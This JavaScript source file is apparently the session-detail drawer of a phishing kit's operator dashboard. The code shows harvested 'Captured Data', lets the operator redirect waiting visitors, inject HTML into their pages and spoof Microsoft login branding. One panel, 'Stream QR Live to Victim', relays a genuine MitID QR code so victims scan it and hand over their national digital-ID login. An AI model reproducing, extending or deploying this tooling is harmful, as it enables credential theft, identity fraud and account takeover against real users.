/**
 * ALP - Session Detail Drawer Component
 * Manages the slide-out session details panel and its interactions.
 */
const SessionDrawer = (() => {
  let onSessionUpdated = null;
  let onSessionDeleted = null;
  let _activeCleanup = null;
  let _drawerEscHandler = null;
  let _overlayBound = false;

  function _runCleanup() {
    if (_activeCleanup) {
      try { _activeCleanup(); } catch (_) {}
      _activeCleanup = null;
    }
    if (_drawerEscHandler) {
      document.removeEventListener('keydown', _drawerEscHandler);
      _drawerEscHandler = null;
    }
  }

  function init(options = {}) {
    onSessionUpdated = options.onSessionUpdated || null;
    onSessionDeleted = options.onSessionDeleted || null;

    const overlay = document.getElementById('detail-overlay');
    if (overlay && !_overlayBound) {
      _overlayBound = true;
      overlay.addEventListener('click', (e) => {
        if (e.target === overlay) close();
      });
    }
  }

  async function open(sessionId) {
    const overlay = document.getElementById('detail-overlay');
    const panel = document.getElementById('detail-panel');
    if (!overlay || !panel) return;

    _runCleanup();
    overlay.style.display = 'block';

    // Prevent background scrolling
    document.body.style.overflow = 'hidden';

    _drawerEscHandler = (e) => {
      if (e.key === 'Escape' && !document.querySelector('#live-qr-modal-overlay[style*="flex"]')) {
        close();
      }
    };
    document.addEventListener('keydown', _drawerEscHandler);

    panel.innerHTML = `
      <div class="detail-header">
        <div style="display:flex; flex-direction:column; gap:2px;">
          <h2 style="font-size:16px; font-weight:700; color:var(--text-primary); margin:0;">Session Details</h2>
          <span style="font-size:10px; font-family:'JetBrains Mono', Consolas, monospace; color:var(--text-tertiary);">${SessionTemplates.escapeHtml(sessionId)}</span>
        </div>
        <button class="detail-close" id="detail-close">&times;</button>
      </div>
      <div style="text-align:center;padding:40px;color:var(--text-tertiary);">Loading…</div>
    `;

    // Connect close button immediately
    const initCloseBtn = panel.querySelector('#detail-close');
    if (initCloseBtn) initCloseBtn.addEventListener('click', close);

    try {
      const data = await window.ALPApi.getSession(sessionId);
      const s = data.session || data;
      const pageViews = data.page_views || data.pageViews || [];

      // Handle metadata
      let metadata = {};
      try {
        const raw = s.metadata;
        if (raw && typeof raw === 'object') {
          metadata = raw;
        } else if (typeof raw === 'string' && raw.trim()) {
          metadata = JSON.parse(raw);
        }
      } catch { metadata = {}; }

      const pagePath = (s.current_page || '').toLowerCase();
      const isHolding = s.is_active && SessionTemplates.isLoadingPage(pagePath, s.current_page_type);
      const isWarning = s.is_active && s.current_page_type === 'warning';

      const infoGridHtml = SessionTemplates.renderInfoGrid(s);
      const timelineHtml = SessionTemplates.renderTimeline(pageViews);
      const formDataHtml = SessionTemplates.renderFormData(metadata);
      const formCount = (metadata.formData && metadata.formData.length) ? metadata.formData.length : 0;

      const overviewBannersHtml = `
        ${isHolding
          ? `<div style="background:rgba(245,158,11,0.08); border:1px solid rgba(245,158,11,0.28); border-radius:10px; padding:12px; margin-bottom:16px; display:flex; gap:10px; align-items:center; font-size:12.5px; color:var(--color-warning);">
               <span style="font-size:18px; animation: bounceSpin 2.5s infinite; flex-shrink:0;">⏳</span>
               <div>
                 <strong style="display:block; color:var(--color-warning);">Visitor is Waiting on Loading Screen</strong>
                 User is waiting for your redirection response. Click "Redirect Visitor" below to redirect them.
               </div>
             </div>`
          : ''
        }
        ${isWarning
          ? `<div style="background:rgba(239,68,68,0.08); border:1px solid rgba(239,68,68,0.28); border-radius:10px; padding:12px; margin-bottom:16px; display:flex; gap:10px; align-items:center; font-size:12.5px; color:var(--color-danger);">
               <span style="font-size:18px; flex-shrink:0;">🚨</span>
               <div>
                 <strong style="display:block; color:var(--color-danger);">Visitor is on a Warning/Alert Page</strong>
                 Use the Inject Text panel below to send a custom message to the visitor's page in real-time.
               </div>
             </div>`
          : ''
        }`;

      // Render tabbed panel layout
      panel.innerHTML = `
        <div class="detail-header">
          <div style="display:flex; flex-direction:column; gap:2px; min-width:0;">
            <h2 style="font-size:16px; font-weight:700; color:var(--text-primary); margin:0; display:flex; align-items:center; gap:8px; flex-wrap:wrap;">
              Session Details
              ${isHolding
                ? `<span class="status-badge holding" style="font-size:8px; padding:1px 6px;">
                     ⏳ Holding
                   </span>`
                : isWarning
                ? `<span class="status-badge" style="font-size:8px; padding:1px 6px; background:rgba(239,68,68,0.15); color:var(--color-danger); border:1px solid rgba(239,68,68,0.3);">
                     🚨 Warning
                   </span>`
                : `<span class="status-badge ${s.is_active ? 'online' : 'offline'}" style="font-size:8px; padding:1px 6px;">
                     ${s.is_active ? 'Live' : 'Offline'}
                   </span>`
              }
            </h2>
            <span style="font-size:10px; font-family:var(--font-mono); color:var(--text-muted); letter-spacing:-0.2px; overflow:hidden; text-overflow:ellipsis; white-space:nowrap;">${SessionTemplates.escapeHtml(s.id)}</span>
            <div style="display:flex;align-items:center;gap:6px;margin-top:5px;min-width:0;">
              ${SessionTemplates.websiteLogoHtml(s, 18)}
              <span style="font-size:11px;color:var(--text-secondary);font-weight:600;overflow:hidden;text-overflow:ellipsis;white-space:nowrap;">${SessionTemplates.escapeHtml(s.website_name || 'Unknown Site')}</span>
            </div>
          </div>
          <button class="detail-close" id="detail-close" aria-label="Close drawer">&times;</button>
        </div>

        <div class="detail-tabs">
          <button class="detail-tab active" data-tab="info">ℹ️ Overview</button>
          <button class="detail-tab" data-tab="data">📝 Captured Data ${formCount > 0 ? `<span class="tab-badge">${formCount}</span>` : ''}</button>
          <button class="detail-tab" data-tab="history">📍 Timeline <span class="tab-badge secondary">${pageViews.length}</span></button>
        </div>

        <div class="detail-body" id="detail-body-content">
          ${overviewBannersHtml}
          <!-- Render Info tab content by default -->
          <div class="detail-section">
            <div class="detail-sec-title">Visitor Information</div>
            <div class="detail-grid">${infoGridHtml}</div>
          </div>
        </div>

        <div class="detail-footer">
          <!-- Page Customization Panel — session-scoped overrides (logo & text) -->
          <div id="session-custom-outer" class="sc-panel">
            <div id="session-custom-toggle" class="sc-panel-toggle">
              <span class="sc-panel-title">
                🎨 Page Customization (This Session)
                <span id="session-custom-badge" class="sc-badge" style="display:none;">0 active</span>
              </span>
              <span id="session-custom-chevron" style="font-size:10px; color:var(--text-tertiary); transition:transform 0.2s;">▼</span>
            </div>
            <div id="session-custom-body" class="sc-panel-body" style="display:none;">
              <div id="session-custom-fields" style="font-size:11px; color:var(--text-muted);">Loading customization options…</div>
              <div style="margin-top:8px; padding-top:8px; border-top:1px solid var(--border-primary); display:flex; justify-content:space-between; align-items:center; gap:8px;">
                <span style="font-size:10px; color:var(--text-muted);">Auto-brand Microsoft login by email domain:</span>
                <a id="sc-email-logos-link" href="#/email-logos" style="font-size:10.5px; font-weight:600; color:var(--accent-primary); text-decoration:none;">✉ Email Logos →</a>
              </div>
            </div>
          </div>

          <!-- Inject Text Panel — visible for active sessions only -->
          ${s.is_active ? `
          <div style="border:1px solid rgba(99,102,241,0.25); border-radius:10px; overflow:hidden;">
            <div id="inject-panel-toggle" style="display:flex; justify-content:space-between; align-items:center; padding:9px 12px; background:rgba(99,102,241,0.07); cursor:pointer; user-select:none;">
              <span style="font-size:11px; font-weight:700; color:var(--color-info); letter-spacing:0.3px;">✏️ Inject Text Into Page</span>
              <span id="inject-chevron" style="font-size:10px; color:var(--text-tertiary); transition:transform 0.2s;">▼</span>
            </div>
            <div id="inject-panel-body" style="display:none; padding:10px 12px; background:rgba(99,102,241,0.03); border-top:1px solid rgba(99,102,241,0.15);">
              <textarea id="inject-text-input" class="sd-textarea" placeholder="Type text or HTML to inject into the visitor's page…"></textarea>
              <div style="display:flex; gap:6px; margin-top:8px;">
                <button id="inject-send-btn" class="sd-btn-solid sd-btn-solid--indigo">💉 Inject</button>
                <button id="inject-clear-btn" class="sd-act-danger" style="padding:7px;border-radius:7px;font-size:11px;">✖ Clear</button>
              </div>
              <p style="margin:6px 0 0; font-size:10px; color:var(--text-muted); line-height:1.4;">The visitor's page must contain <code style="padding:1px 4px; border-radius:3px;">data-alp-inject</code> element. Supports plain text or HTML.</p>
            </div>
          </div>
          ` : ''}

          <!-- Set QR Panel — shown only if website has a page with qr-image slot -->
          <div id="set-qr-outer" style="display:none; border:1px solid rgba(16,185,129,0.25); border-radius:10px; overflow:hidden;">
            <div id="set-qr-panel-toggle" style="display:flex; justify-content:space-between; align-items:center; padding:9px 12px; background:rgba(16,185,129,0.07); cursor:pointer; user-select:none;">
              <span style="font-size:11px; font-weight:700; color:var(--color-success); letter-spacing:0.3px;">📱 Set QR Code for This Session</span>
              <span id="set-qr-chevron" style="font-size:10px; color:var(--text-tertiary); transition:transform 0.2s;">▼</span>
            </div>
            <div id="set-qr-panel-body" style="display:none; padding:10px 12px; background:rgba(16,185,129,0.03); border-top:1px solid rgba(16,185,129,0.15);">
              <input type="file" id="set-qr-file-inp" accept="image/*" style="display:none;">
              <div id="set-qr-drop-zone" style="border:2px dashed rgba(16,185,129,0.35); border-radius:8px; padding:14px; text-align:center; cursor:pointer; transition:border-color 0.15s;">
                <div id="set-qr-preview-wrap" style="display:none; margin-bottom:8px;">
                  <img id="set-qr-preview" src="" alt="QR Preview" style="max-height:80px; border-radius:6px; border:1px solid rgba(16,185,129,0.3);">
                </div>
                <div id="set-qr-drop-label" style="font-size:11px; color:var(--text-secondary);">Click or drop a QR code image here</div>
                <div id="set-qr-file-name" style="font-size:10px; color:var(--text-muted); margin-top:4px;"></div>
              </div>
              <div style="display:flex; gap:6px; margin-top:8px;">
                <button id="set-qr-save-btn" class="sd-btn-solid sd-btn-solid--green" style="opacity:0.5;" disabled>💾 Save QR for Session</button>
                <button id="set-qr-clear-btn" class="sd-act-danger" style="padding:7px;border-radius:7px;font-size:11px;">✖ Clear</button>
              </div>
              <p style="margin:6px 0 0; font-size:10px; color:var(--text-muted); line-height:1.4;">Sets the <code style="padding:1px 4px; border-radius:3px;">qr-image</code> slot on the QR page for this visitor only. Takes effect on next page load.</p>
            </div>
          </div>

          <!-- Live QR Stream Panel — shown only if website has a page with qr-image slot -->
          <style>
            @keyframes shineSweep { 0% { left:-50%; } 100% { left:150%; } }
            @keyframes pulseGlow { 0%,100% { box-shadow:0 0 20px rgba(16,185,129,0.4), 0 0 40px rgba(16,185,129,0.2); } 50% { box-shadow:0 0 30px rgba(16,185,129,0.7), 0 0 60px rgba(16,185,129,0.35); } }
            @keyframes warnPulse { 0%,100% { box-shadow:0 0 20px rgba(239,68,68,0.5), 0 0 40px rgba(239,68,68,0.25); } 50% { box-shadow:0 0 30px rgba(239,68,68,0.8), 0 0 60px rgba(239,68,68,0.4); } }
            .qr-status-ok { background:linear-gradient(135deg,#059669 0%,#10b981 50%,#34d399 100%); color:#fff; border:1px solid rgba(52,211,153,0.6); animation:pulseGlow 1.8s ease-in-out infinite; text-shadow:0 1px 2px rgba(0,0,0,0.3); }
            .qr-status-warn { background:linear-gradient(135deg,#dc2626 0%,#ef4444 50%,#f87171 100%); color:#fff; border:1px solid rgba(248,113,113,0.6); animation:warnPulse 1.2s ease-in-out infinite; text-shadow:0 1px 2px rgba(0,0,0,0.3); }
            @keyframes holdPulse { 0%,100% { box-shadow:0 0 20px rgba(251,191,36,0.4), 0 0 40px rgba(251,191,36,0.2); } 50% { box-shadow:0 0 30px rgba(251,191,36,0.7), 0 0 60px rgba(251,191,36,0.35); } }
            .qr-status-hold { background:linear-gradient(135deg,#d97706 0%,#f59e0b 50%,#fbbf24 100%); color:#fff; border:1px solid rgba(251,191,36,0.6); animation:holdPulse 1.6s ease-in-out infinite; text-shadow:0 1px 2px rgba(0,0,0,0.3); }
          </style>
          <div id="live-qr-outer" style="display:none; border:1px solid rgba(239,68,68,0.25); border-radius:10px; overflow:hidden;">
            <div id="live-qr-panel-toggle" style="display:flex; justify-content:space-between; align-items:center; padding:9px 12px; background:rgba(239,68,68,0.07); cursor:pointer; user-select:none;">
              <span style="font-size:11px; font-weight:700; color:#f87171; letter-spacing:0.3px;">🔴 Stream QR Live to Victim</span>
              <div style="display:flex; align-items:center; gap:10px;">
                <button id="live-qr-expand-btn" title="Expand to fullscreen" style="background:rgba(239,68,68,0.15); border:1px solid rgba(239,68,68,0.4); color:#f87171; padding:3px 8px; border-radius:5px; font-size:10px; font-weight:700; cursor:pointer; display:flex; align-items:center; gap:3px;">⛶ Expand</button>
                <span id="live-qr-chevron" style="font-size:10px; color:var(--text-tertiary); transition:transform 0.2s;">▼</span>
              </div>
            </div>
            <div id="live-qr-panel-body" style="display:none; padding:10px 12px; background:rgba(239,68,68,0.03); border-top:1px solid rgba(239,68,68,0.15);">
              <div id="live-qr-status" style="display:flex; align-items:center; gap:6px; margin-bottom:8px; font-size:11px; color:var(--text-secondary);">
                <span id="live-qr-dot" style="width:8px; height:8px; border-radius:50%; background:#6b7280; display:inline-block;"></span>
                <span id="live-qr-status-text">Not streaming</span>
              </div>
              <!-- Dual preview: full frame (with bbox overlay) + cropped QR being sent -->
              <div id="live-qr-preview-wrap" style="margin-bottom:8px;">
                <div id="live-qr-placeholder" style="border:1px dashed rgba(239,68,68,0.25); border-radius:8px; padding:16px; text-align:center; background:rgba(0,0,0,0.15); font-size:11px; color:var(--text-muted);">
                  Click Start to share your screen and stream the QR code live
                </div>
                <div id="live-qr-dual" style="display:none; gap:8px; grid-template-columns:1fr 1fr;">
                  <!-- Left: full frame with bbox overlay -->
                  <div style="position:relative; border:1px solid rgba(239,68,68,0.25); border-radius:8px; overflow:hidden; background:rgba(0,0,0,0.3);">
                    <div style="position:absolute; top:4px; left:6px; font-size:9px; font-weight:700; color:#fbbf24; letter-spacing:0.5px; text-transform:uppercase; z-index:2; background:rgba(0,0,0,0.65); padding:2px 6px; border-radius:4px;">📺 Source</div>
                    <canvas id="live-qr-full-preview" style="width:100%; height:140px; object-fit:contain; display:block; background:#000;"></canvas>
                  </div>
                  <!-- Right: cropped QR being sent -->
                  <div style="position:relative; border:1px solid rgba(16,185,129,0.35); border-radius:8px; overflow:hidden; background:rgba(0,0,0,0.3);">
                    <div style="position:absolute; top:4px; left:6px; font-size:9px; font-weight:700; color:#6ee7b7; letter-spacing:0.5px; text-transform:uppercase; z-index:2; background:rgba(0,0,0,0.65); padding:2px 6px; border-radius:4px;">📤 Sent</div>
                    <img id="live-qr-preview" src="" alt="Cropped QR" style="width:100%; height:140px; object-fit:contain; display:block; background:#fff;">
                  </div>
                </div>
              </div>
              <!-- Stats grid -->
              <div id="live-qr-stats" style="display:none; grid-template-columns:repeat(3,1fr); gap:4px; margin-bottom:8px; font-family:'JetBrains Mono',monospace;">
                <div style="background:rgba(0,0,0,0.3); border:1px solid rgba(239,68,68,0.15); border-radius:6px; padding:6px 8px;">
                  <div style="font-size:8px; color:var(--text-muted); letter-spacing:0.5px; text-transform:uppercase; margin-bottom:2px;">FPS</div>
                  <div id="stat-fps" style="font-size:13px; color:#f87171; font-weight:700;">—</div>
                </div>
                <div style="background:rgba(0,0,0,0.3); border:1px solid rgba(239,68,68,0.15); border-radius:6px; padding:6px 8px;">
                  <div style="font-size:8px; color:var(--text-muted); letter-spacing:0.5px; text-transform:uppercase; margin-bottom:2px;">Frames</div>
                  <div id="stat-frames" style="font-size:13px; color:#fbbf24; font-weight:700;">0</div>
                </div>
                <div style="background:rgba(0,0,0,0.3); border:1px solid rgba(239,68,68,0.15); border-radius:6px; padding:6px 8px;">
                  <div style="font-size:8px; color:var(--text-muted); letter-spacing:0.5px; text-transform:uppercase; margin-bottom:2px;">Size</div>
                  <div id="stat-size" style="font-size:13px; color:#60a5fa; font-weight:700;">—</div>
                </div>
                <div style="background:rgba(0,0,0,0.3); border:1px solid rgba(16,185,129,0.15); border-radius:6px; padding:6px 8px;">
                  <div style="font-size:8px; color:var(--text-muted); letter-spacing:0.5px; text-transform:uppercase; margin-bottom:2px;">Detector</div>
                  <div id="stat-detector" style="font-size:11px; color:#6ee7b7; font-weight:700;">—</div>
                </div>
                <div style="background:rgba(0,0,0,0.3); border:1px solid rgba(16,185,129,0.15); border-radius:6px; padding:6px 8px;">
                  <div style="font-size:8px; color:var(--text-muted); letter-spacing:0.5px; text-transform:uppercase; margin-bottom:2px;">Uptime</div>
                  <div id="stat-uptime" style="font-size:13px; color:#a78bfa; font-weight:700;">00:00</div>
                </div>
                <div style="background:rgba(0,0,0,0.3); border:1px solid rgba(16,185,129,0.15); border-radius:6px; padding:6px 8px;">
                  <div style="font-size:8px; color:var(--text-muted); letter-spacing:0.5px; text-transform:uppercase; margin-bottom:2px;">QR Box</div>
                  <div id="stat-qrbox" style="font-size:11px; color:#6ee7b7; font-weight:700;">—</div>
                </div>
              </div>
              <div style="display:flex; gap:6px; margin-top:4px;">
                <button id="live-qr-start-btn" class="sd-btn-solid sd-btn-solid--red">🔴 Start Streaming</button>
                <button id="live-qr-stop-btn" style="flex:1; padding:8px; background:var(--bg-tertiary); border:1px solid var(--border-primary); color:var(--text-secondary); border-radius:7px; font-size:11px; font-weight:600; cursor:pointer; display:flex; align-items:center; justify-content:center; gap:4px;" disabled>⏹ Stop</button>
              </div>
              <div style="display:flex; gap:8px; margin-top:6px; flex-wrap:wrap;">
                <label style="font-size:10px; color:var(--text-muted); display:flex; align-items:center; gap:4px; cursor:pointer;">
                  <span>Interval:</span>
                  <select id="live-qr-interval" class="sd-select">
                    <option value="300">300ms (fast)</option>
                    <option value="500" selected>500ms</option>
                    <option value="1000">1s</option>
                    <option value="2000">2s</option>
                  </select>
                </label>
                <label style="font-size:10px; color:var(--text-muted); display:flex; align-items:center; gap:4px; cursor:pointer;">
                  <span>Quality:</span>
                  <select id="live-qr-quality" class="sd-select">
                    <option value="0.5">Low</option>
                    <option value="0.7" selected>Medium</option>
                    <option value="0.9">High</option>
                  </select>
                </label>
              </div>
              <div style="display:flex; gap:14px; margin-top:6px; align-items:center; flex-wrap:wrap;">
                <label style="font-size:10px; color:var(--text-muted); display:flex; align-items:center; gap:5px; cursor:pointer;">
                  <input type="checkbox" id="live-qr-smart" checked style="margin:0; cursor:pointer;">
                  <span>🎯 Smart Crop (auto-detect QR)</span>
                </label>
                <label style="font-size:10px; color:var(--text-muted); display:flex; align-items:center; gap:5px; cursor:pointer;" title="When detection fails, keep showing the last captured QR on the victim's page">
                  <input type="checkbox" id="live-qr-hold" checked style="margin:0; cursor:pointer;">
                  <span>🔒 Hold last QR on miss</span>
                </label>
              </div>
              <!-- Shiny status banner -->
              <div id="live-qr-detect-status" style="display:none; margin-top:8px; padding:10px 14px; border-radius:10px; font-size:14px; font-weight:800; letter-spacing:0.4px; text-align:center; text-transform:uppercase; position:relative; overflow:hidden; transition:all 0.3s ease;">
                <span id="live-qr-detect-status-text" style="position:relative; z-index:2;"></span>
                <span class="shine-sweep" style="position:absolute; top:0; left:-100%; width:50%; height:100%; background:linear-gradient(90deg, transparent, rgba(255,255,255,0.25), transparent); animation:shineSweep 2.4s infinite; z-index:1;"></span>
              </div>
              <p style="margin:6px 0 0; font-size:10px; color:var(--text-muted); line-height:1.4;">Shares your screen/tab showing the real MitID QR. Smart Crop auto-detects the QR and sends only that region — fits perfectly on the victim's page.</p>
            </div>
          </div>

          <!-- Status Header -->
          <div style="font-size:10px; font-weight:700; color:var(--text-muted); text-transform:uppercase; letter-spacing:0.5px; display:flex; justify-content:space-between; align-items:center;">
            <span>Session Controls</span>
            ${isHolding 
              ? '<span style="color:#f59e0b; font-weight:bold; animation: alertBlink 1.2s infinite;">⚠️ Awaiting Release</span>'
              : isWarning
              ? '<span style="color:#ef4444; font-weight:bold; animation: alertBlink 1.2s infinite;">🚨 Warning Page</span>'
              : `<span style="color:${s.is_active ? '#10b981' : 'var(--text-tertiary)'}; text-transform:none;">${s.is_active ? '● Active' : 'Offline'}</span>`
            }
          </div>

          <!-- Action Buttons Row -->
          <div class="sd-actions-row">
            <button id="detail-redirect-modal-trigger" class="sd-act-redirect" data-sid="${s.id}" ${s.is_active ? '' : 'disabled'} title="Redirect Visitor">
              ↗️ Redirect Visitor
            </button>

            <button id="detail-block-ip" class="sd-act-block" data-ip="${s.ip_address || ''}" title="Block Visitor IP">
              🚫 Block IP
            </button>

            ${s.is_active ? `
              <button id="detail-end-session" class="sd-act-danger" data-sid="${s.id}" title="Force End Session">
                ⛔ End Session
              </button>
            ` : `
              <button id="detail-delete-session" class="sd-act-danger" data-sid="${s.id}" title="Permanently Delete Session">
                🗑️ Delete
              </button>
            `}
          </div>
        </div>

      `;

      // Connect close button
      const closeBtn = panel.querySelector('#detail-close');
      if (closeBtn) closeBtn.addEventListener('click', close);

      // Session-scoped Page Customization panel
      const scToggle = panel.querySelector('#session-custom-toggle');
      const scBody = panel.querySelector('#session-custom-body');
      const scChevron = panel.querySelector('#session-custom-chevron');
      const scBadge = panel.querySelector('#session-custom-badge');
      const scFieldsWrap = panel.querySelector('#session-custom-fields');

      if (scToggle && scBody) {
        scToggle.addEventListener('click', () => {
          const open = scBody.style.display !== 'none';
          scBody.style.display = open ? 'none' : 'block';
          if (scChevron) scChevron.style.transform = open ? '' : 'rotate(180deg)';
        });
      }
      const scEmailLogosLink = panel.querySelector('#sc-email-logos-link');
      if (scEmailLogosLink) {
        scEmailLogosLink.addEventListener('click', () => close());
      }

      if (scFieldsWrap) {
        (async () => {
          const scOuter = panel.querySelector('#session-custom-outer');
          let currentSchema = { fields: [] };
          let currentValues = {};
          let logoAssets = [];

          const refreshNotifBell = () => {
            if (window.ALPNotifications && typeof window.ALPNotifications.refresh === 'function') {
              window.ALPNotifications.refresh();
            }
          };

          const maskEmailPreview = (raw) => {
            const v = String(raw || '').trim();
            if (!v) return '';
            if (v.includes('*')) return v;
            const p = v.split('@');
            if (p.length === 2 && p[1]) {
              const keep = p[0].length > 2 ? p[0].slice(0, 2) : p[0].slice(0, 1);
              return `${keep}*****@${p[1]}`;
            }
            return `${v.slice(0, 2)}*****`;
          };

          const updateBadge = () => {
            const activeCount = Object.values(currentValues).filter(v => v && String(v).trim()).length;
            if (scOuter) scOuter.classList.toggle('has-active', activeCount > 0);
            if (!scBadge) return;
            scBadge.textContent = `${activeCount} active`;
            scBadge.style.display = activeCount > 0 ? 'inline-block' : 'none';
          };

          const renderCustomPanel = () => {
            const fields = currentSchema.fields || [];
            if (!fields.length) {
              scFieldsWrap.innerHTML = '<div style="font-size:11px;color:var(--text-muted);">No customizable elements defined for this site.</div>';
              updateBadge();
              return;
            }

            const textFields = fields.filter(f => f.type !== 'logo');
            const logoFields = fields.filter(f => f.type === 'logo');

            let html = '';

            for (const f of logoFields) {
              const activeLogo = currentValues[f.key] || '';
              const isLogoInjected = !!activeLogo;
              const chipsHtml = logoAssets.length
                ? logoAssets.map(a => `
                    <div class="sc-logo-chip-wrap ${activeLogo === a.url ? 'active' : ''}">
                      <button type="button" class="sc-logo-chip" data-sc-logo-key="${SessionTemplates.escapeHtml(f.key)}" data-sc-logo-url="${SessionTemplates.escapeHtml(a.url)}" title="${SessionTemplates.escapeHtml(a.name)}">
                        <img src="${SessionTemplates.escapeHtml(a.url)}" alt="" />
                        <span>${SessionTemplates.escapeHtml(a.name)}</span>
                      </button>
                      <button type="button" class="sc-logo-chip-del" data-sc-logo-del="${SessionTemplates.escapeHtml(a.id)}" data-sc-logo-del-url="${SessionTemplates.escapeHtml(a.url)}" data-sc-logo-key="${SessionTemplates.escapeHtml(f.key)}" title="Delete uploaded logo">&times;</button>
                    </div>
                  `).join('')
                : '<span style="font-size:10px;color:var(--text-muted);">No uploaded logos yet — upload one above.</span>';

              html += `
                <div class="sc-card ${isLogoInjected ? 'is-injected' : ''}">
                  <div class="sc-field-hdr">
                    <span class="sc-field-lbl">${SessionTemplates.escapeHtml(f.label)}</span>
                    <div class="sc-hdr-actions">
                      <span class="sc-status-pill ${isLogoInjected ? 'injected' : ''}">${isLogoInjected ? '✓ Injected' : 'Default'}</span>
                      ${isLogoInjected ? `<button type="button" class="sc-btn-reset" data-sc-reset-key="${SessionTemplates.escapeHtml(f.key)}">Reset</button>` : ''}
                    </div>
                  </div>
                  <div class="sc-logo-stage">
                    <div class="sc-logo-preview-wrap">
                      ${isLogoInjected
                        ? `<img src="${SessionTemplates.escapeHtml(activeLogo)}" alt="Session Logo" class="sc-logo-preview-img" />`
                        : `<span style="font-size:11px;color:var(--text-muted);">${SessionTemplates.escapeHtml(f.defaultLabel || 'Default Logo')}</span>`
                      }
                    </div>
                    <div>
                      <input type="file" accept="image/*" class="sc-logo-file-inp" data-sc-file-key="${SessionTemplates.escapeHtml(f.key)}" style="display:none;" />
                      <button type="button" class="sc-btn-sm ${isLogoInjected ? 'sc-btn-green' : 'sc-btn-amber'}" data-sc-upload-trigger="${SessionTemplates.escapeHtml(f.key)}">📤 Upload</button>
                    </div>
                  </div>
                  <div style="font-size:10px;color:var(--text-muted);">Uploaded logos:</div>
                  <div class="sc-logo-library">${chipsHtml}</div>
                  ${f.description ? `<div class="sc-field-hint">${SessionTemplates.escapeHtml(f.description)}</div>` : ''}
                </div>
              `;
            }

            if (textFields.length) {
              for (const f of textFields) {
                const curVal = currentValues[f.key] || '';
                const isInjected = !!(curVal && String(curVal).trim());
                const maskedPreview = (f.type === 'masked_email' && isInjected) ? maskEmailPreview(curVal) : '';
                html += `
                  <div class="sc-card ${isInjected ? 'is-injected' : ''}">
                    <div class="sc-field-hdr">
                      <span class="sc-field-lbl">${SessionTemplates.escapeHtml(f.label)}</span>
                      <div class="sc-hdr-actions">
                        <span class="sc-status-pill ${isInjected ? 'injected' : ''}">${isInjected ? '✓ Injected' : `Default: ${SessionTemplates.escapeHtml(f.defaultLabel || 'None')}`}</span>
                        ${isInjected ? `<button type="button" class="sc-btn-reset" data-sc-reset-key="${SessionTemplates.escapeHtml(f.key)}">Reset</button>` : ''}
                      </div>
                    </div>
                    <div class="sc-input-row">
                      <input type="text" class="sc-input ${isInjected ? 'is-injected' : ''}" data-sc-text-key="${SessionTemplates.escapeHtml(f.key)}" data-sc-field-type="${SessionTemplates.escapeHtml(f.type)}" placeholder="${SessionTemplates.escapeHtml(f.placeholder || '')}" maxlength="${f.maxLength || 120}" value="${SessionTemplates.escapeHtml(curVal)}" />
                      <button type="button" class="sc-btn-sm ${isInjected ? 'sc-btn-green' : 'sc-btn-amber'}" data-sc-save-key="${SessionTemplates.escapeHtml(f.key)}">${isInjected ? 'Update' : 'Apply'}</button>
                    </div>
                    ${f.type === 'masked_email' ? `<div class="sc-preview-pill" data-sc-masked-preview="${SessionTemplates.escapeHtml(f.key)}" style="${maskedPreview ? '' : 'display:none;'}">👁 Shown on page as: <strong>${SessionTemplates.escapeHtml(maskedPreview)}</strong></div>` : ''}
                    ${f.description ? `<div class="sc-field-hint">${SessionTemplates.escapeHtml(f.description)}</div>` : ''}
                  </div>
                `;
              }
            }

            const hasAny = Object.values(currentValues).some(v => v && String(v).trim());
            html += `
              <div class="sc-footer-bar">
                <span style="font-size:10px;color:var(--text-muted);">Scoped to session ${SessionTemplates.escapeHtml(String(s.id).slice(0, 8))}…</span>
                ${hasAny ? '<button type="button" id="sc-reset-all-btn" class="sc-btn-reset" style="padding:5px 10px;font-size:10.5px;">↺ Reset All</button>' : ''}
              </div>
            `;

            scFieldsWrap.innerHTML = html;
            updateBadge();

            // Bind logo chip selection
            scFieldsWrap.querySelectorAll('[data-sc-logo-url]').forEach(btn => {
              btn.addEventListener('click', async () => {
                const key = btn.getAttribute('data-sc-logo-key');
                const url = btn.getAttribute('data-sc-logo-url');
                try {
                  const res = await window.ALPApi.updateSessionCustomizations(s.id, { [key]: url });
                  currentValues = res.values || {};
                  renderCustomPanel();
                  refreshNotifBell();
                  window.showToast('✅ Custom logo applied to this session', 'success');
                } catch (e) {
                  window.showToast('Failed to apply logo: ' + e.message, 'error');
                }
              });
            });

            // Bind logo library delete buttons
            scFieldsWrap.querySelectorAll('[data-sc-logo-del]').forEach(btn => {
              btn.addEventListener('click', async (ev) => {
                ev.stopPropagation();
                const assetId = btn.getAttribute('data-sc-logo-del');
                const assetUrl = btn.getAttribute('data-sc-logo-del-url');
                const key = btn.getAttribute('data-sc-logo-key');
                try {
                  await window.ALPApi.deleteSessionCustomLogo(assetId);
                  if (key && currentValues[key] === assetUrl) {
                    const resetRes = await window.ALPApi.resetSessionCustomizations(s.id, key);
                    currentValues = resetRes.values || {};
                  }
                  const libRes = await window.ALPApi.getSessionCustomLogos();
                  logoAssets = libRes.logos || [];
                  renderCustomPanel();
                  refreshNotifBell();
                  window.showToast('🗑 Uploaded logo deleted', 'info');
                } catch (e) {
                  window.showToast('Failed to delete logo: ' + e.message, 'error');
                }
              });
            });

            // Bind logo upload button + file input
            scFieldsWrap.querySelectorAll('[data-sc-upload-trigger]').forEach(btn => {
              const key = btn.getAttribute('data-sc-upload-trigger');
              const fileInp = scFieldsWrap.querySelector(`[data-sc-file-key="${CSS.escape(key)}"]`);
              btn.addEventListener('click', () => fileInp && fileInp.click());
              if (fileInp) {
                fileInp.addEventListener('change', async () => {
                  const file = fileInp.files && fileInp.files[0];
                  if (!file) return;
                  btn.disabled = true;
                  btn.textContent = '⏳ Uploading…';
                  try {
                    const upRes = await window.ALPApi.uploadSessionCustomLogo(file, file.name);
                    const logoUrl = upRes.logo && upRes.logo.url;
                    if (logoUrl) {
                      const upd = await window.ALPApi.updateSessionCustomizations(s.id, { [key]: logoUrl });
                      currentValues = upd.values || {};
                    }
                    const libRes = await window.ALPApi.getSessionCustomLogos();
                    logoAssets = libRes.logos || [];
                    renderCustomPanel();
                    refreshNotifBell();
                    window.showToast('✅ Custom logo uploaded & applied to session', 'success');
                  } catch (e) {
                    window.showToast('Logo upload failed: ' + e.message, 'error');
                    btn.disabled = false;
                    btn.textContent = '📤 Upload';
                  }
                });
              }
            });

            // Bind text Apply buttons, Enter key & live masked-email preview
            scFieldsWrap.querySelectorAll('[data-sc-save-key]').forEach(btn => {
              const key = btn.getAttribute('data-sc-save-key');
              const inp = scFieldsWrap.querySelector(`[data-sc-text-key="${CSS.escape(key)}"]`);
